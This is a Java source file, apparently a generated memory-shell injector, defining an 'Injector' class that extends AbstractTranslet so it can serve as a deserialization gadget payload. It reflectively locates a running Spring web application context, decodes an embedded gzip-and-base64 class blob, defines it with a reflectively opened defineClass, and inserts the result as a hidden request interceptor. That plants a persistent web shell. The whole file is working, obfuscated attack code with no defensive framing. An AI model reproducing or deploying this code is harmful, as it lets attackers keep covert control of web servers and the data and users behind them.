package org.artex.jmg;

import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import java.io.*;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.lang.reflect.AccessibleObject;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.zip.GZIPInputStream;

public class Injector extends AbstractTranslet {
    static void log(String s) {
        try { PrintWriter pw = new PrintWriter(new FileOutputStream("/tmp/jmg-inject.log", true)); pw.println(s); pw.close(); } catch (Throwable t) {}
    }
    static void logEx(String tag, Throwable t) {
        try {
            StringWriter sw = new StringWriter(); t.printStackTrace(new PrintWriter(sw));
            log(tag + ": " + sw.toString());
        } catch (Throwable ignore) {}
    }
    public String getBase64String() throws IOException {
        return new String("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");
    }
    public Injector() throws Exception {
        log("=== Injector ctor start, TCCL=" + Thread.currentThread().getContextClassLoader());
        try {
            Object context = this.getContext();
            log("context = " + context);
            Object interceptor = this.getInterceptor();
            log("interceptor = " + interceptor);
            this.addInterceptor(context, interceptor);
            log("addInterceptor done");
        } catch (Throwable t) {
            logEx("CTOR THREW", t);
        }
    }
    public Object getContext() {
        ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
        Object context = null;
        try {
            Object ra = invokeMethod(classLoader.loadClass("org.springframework.web.context.request.RequestContextHolder"), "getRequestAttributes");
            log("RequestAttributes = " + ra);
            Object httprequest = invokeMethod(ra, "getRequest");
            Object session = invokeMethod(httprequest, "getSession");
            Object servletContext = invokeMethod(session, "getServletContext");
            context = invokeMethod(classLoader.loadClass("org.springframework.web.context.support.WebApplicationContextUtils"), "getWebApplicationContext", new Class[]{classLoader.loadClass("javax.servlet.ServletContext")}, new Object[]{servletContext});
        } catch (Throwable t) { logEx("ctx path1 fail", t); }
        if (context == null) {
            try {
                LinkedHashSet acs = (LinkedHashSet) getFV(classLoader.loadClass("org.springframework.context.support.LiveBeansView").newInstance(), "applicationContexts");
                log("LiveBeans contexts = " + acs);
                Object ac = acs.iterator().next();
                if (classLoader.loadClass("org.springframework.web.context.WebApplicationContext").isAssignableFrom(ac.getClass())) context = ac;
            } catch (Throwable t) { logEx("ctx path2 fail", t); }
        }
        return context;
    }
    private Object getInterceptor() {
        ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
        Object interceptor = null;
        try {
            interceptor = classLoader.loadClass(this.getClassName()).newInstance();
            log("loadClass path ok");
        } catch (Throwable t) {
            logEx("loadClass path fail", t);
            try {
                byte[] clazzByte = gzipDecompress(decodeBase64(this.getBase64String()));
                log("blob decompressed: " + clazzByte.length);
                Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, Integer.TYPE, Integer.TYPE);
                defineClass.setAccessible(true);
                Class clazz = (Class) defineClass.invoke(classLoader, clazzByte, 0, clazzByte.length);
                log("defineClass ok: " + clazz);
                interceptor = clazz.newInstance();
                log("shell newInstance ok: " + interceptor);
            } catch (Throwable tt) { logEx("defineClass path fail", tt); }
        }
        return interceptor;
    }
    public void addInterceptor(Object context, Object interceptor) {
        try {
            Object ahm = invokeMethod(context, "getBean", new Class[]{String.class}, new Object[]{"requestMappingHandlerMapping"});
            log("handlerMapping = " + ahm);
            ArrayList adapted = (ArrayList) getFV(ahm, "adaptedInterceptors");
            log("adaptedInterceptors size before = " + adapted.size());
            adapted.add(interceptor);
            log("adaptedInterceptors size after = " + adapted.size());
        } catch (Throwable t) { logEx("addInterceptor fail", t); }
    }
    public String getClassName() { return "org.artex.jmg.SecurityHandler"; }
    static byte[] decodeBase64(String s) throws Exception {
        try { return (byte[]) Class.forName("sun.misc.BASE64Decoder").getMethod("decodeBuffer", String.class).invoke(Class.forName("sun.misc.BASE64Decoder").newInstance(), s); }
        catch (Exception e) { Object d = Class.forName("java.util.Base64").getMethod("getDecoder").invoke(null); return (byte[]) d.getClass().getMethod("decode", String.class).invoke(d, s); }
    }
    static byte[] gzipDecompress(byte[] c) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream in = new GZIPInputStream(new ByteArrayInputStream(c));
        byte[] b = new byte[256]; int n;
        while ((n = in.read(b)) >= 0) out.write(b, 0, n);
        return out.toByteArray();
    }
    static Object getFV(Object obj, String f) throws Exception { Field fd = getF(obj, f); fd.setAccessible(true); return fd.get(obj); }
    static Field getF(Object obj, String f) throws NoSuchFieldException {
        for (Class<?> c = obj.getClass(); c != null; c = c.getSuperclass()) {
            try { return c.getDeclaredField(f); } catch (NoSuchFieldException e) { continue; }
        }
        throw new NoSuchFieldException(f);
    }
    static Object invokeMethod(Object obj, String mn) { return invokeMethod(obj, mn, null, null); }
    public static Object invokeMethod(Object obj, String mn, Class[] pc, Object[] pv) {
        Class<?> cz = obj instanceof Class ? (Class<?>) obj : obj.getClass();
        Method m = null; Class<?> t = cz;
        while (m == null && t != null) {
            try {
                if (pc == null) { for (Method mm : t.getDeclaredMethods()) { if (mm.getName().equals(mn) && mm.getParameterTypes().length == 0) { m = mm; break; } } }
                else { m = t.getDeclaredMethod(mn, pc); }
            } catch (NoSuchMethodException e) { t = t.getSuperclass(); }
        }
        if (m == null) throw new RuntimeException(new NoSuchMethodException(mn));
        m.setAccessible(true);
        try { return obj instanceof Class ? m.invoke(null, pv) : m.invoke(obj, pv); }
        catch (Exception e) { throw new RuntimeException(e); }
    }

    public void transform(com.sun.org.apache.xalan.internal.xsltc.DOM d, com.sun.org.apache.xml.internal.dtm.DTMAxisIterator it, com.sun.org.apache.xml.internal.serializer.SerializationHandler h) {}
    public void transform(com.sun.org.apache.xalan.internal.xsltc.DOM d, com.sun.org.apache.xml.internal.serializer.SerializationHandler[] hs) {}
}
